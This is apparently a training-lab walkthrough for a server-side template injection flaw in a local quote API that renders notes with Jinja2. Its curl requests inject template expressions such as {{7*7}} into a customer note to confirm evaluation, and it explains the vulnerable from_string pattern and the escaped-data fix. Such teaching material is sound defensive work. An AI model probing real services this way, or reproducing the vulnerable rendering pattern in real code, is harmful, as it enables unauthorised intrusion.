# Walkthrough: Quote API (REST-01)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-quote-notes`) · **Account:** `marcus.lindqvist` ·
**API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. Get a key and read the document

Sign in to NexaFlow as `marcus.lindqvist` and open **My account** (or **Developers** in the user menu). The
**API access** card shows your key, `nfk_` followed by 32 hex characters. Every request below sends it in the
`X-API-Key` header.

```bash
curl -s http://127.0.0.1:8580/api/v2/me -H "X-API-Key: <your key from /account>"
```

```json
{"email":"marcus.lindqvist@kestrelridge.example","full_name":"Marcus Lindqvist","permissions":[...],"role":"finance","username":"marcus.lindqvist"}
```

`http://127.0.0.1:8580/api/openapi.json` documents `POST /quotes/preview`: a `customer` account number, `lines`
(`sku`, `quantity`) and `notes`, an array of `QuoteNote` objects with an `audience` (`customer` or `internal`)
and a `text`. `GET /api/v2/products` lists the SKUs.

## 2. Get the body's shape right

A plain string for `notes` is refused, and the error says what the API wants:

```bash
curl -s http://127.0.0.1:8580/api/v2/quotes/preview -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d '{"customer":"KRD-10053","lines":[{"sku":"KR-1001","quantity":50}],"notes":"Delivery on Monday"}'
```

```json
{"error":{"code":"invalid_request","field":"notes","message":"notes must be an array of note objects, for example [{\"audience\": \"customer\", \"text\": \"Delivery within five working days.\"}]. audience is \"customer\" (printed on the quote) or \"internal\"."}}
```

With an array of objects the quote is priced (50 × £14.20 = £710.00, VAT £142.00) and its document comes back
in `html`. A `customer` note is printed under the totals; an `internal` note is not.

## 3. Probe the customer note

```bash
curl -s http://127.0.0.1:8580/api/v2/quotes/preview -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d '{"customer":"KRD-10053","lines":[{"sku":"KR-1001","quantity":50}],"notes":[{"audience":"customer","text":"{{7*7}}"}]}'
```

The notes box of `html` holds `<p class="nf-quote-note">49</p>`: the text was evaluated by a template engine.
`{{7*'7'}}` gives `7777777`, which is Jinja2.

## 4. Compute the designated value

The lab page shows two operands for this reset, for example 9725 and 7140. Ask the rendering service to
multiply them in `notes[0].text`:

```bash
curl -s http://127.0.0.1:8580/api/v2/quotes/preview -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d '{"customer":"KRD-10053","lines":[{"sku":"KR-1001","quantity":50}],"notes":[{"audience":"customer","text":"{{9725*7140}}"}]}'
```

The quote's notes box shows `69436500`, and the lab page reports *The server computed 9725 × 7140 = 69436500 in
the quote.preview response*. Use your own operands; a number you type yourself (for example as a quantity or
in a note) does not count.

## 5. Why it works

The API checks types only: `notes[].text` must be a string, and `{{9725*7140}}` is one. `vulnerable_preview()`
then replaces the notes loop of `quote.html` with one `<p>` per customer note, so the note text becomes part of
the template source, and `env.from_string(source).render(...)` evaluates it. Internal notes are never printed,
so they never reach the template.

## 6. The fix

Click **Run against the patched build** and send the request from step 4 again. The notes box now shows the
text `{{9725*7140}}`. `secure_preview()` renders the fixed `quote.html` through a `FileSystemLoader` and passes
the notes as a list of strings; the loop prints each one as escaped text.
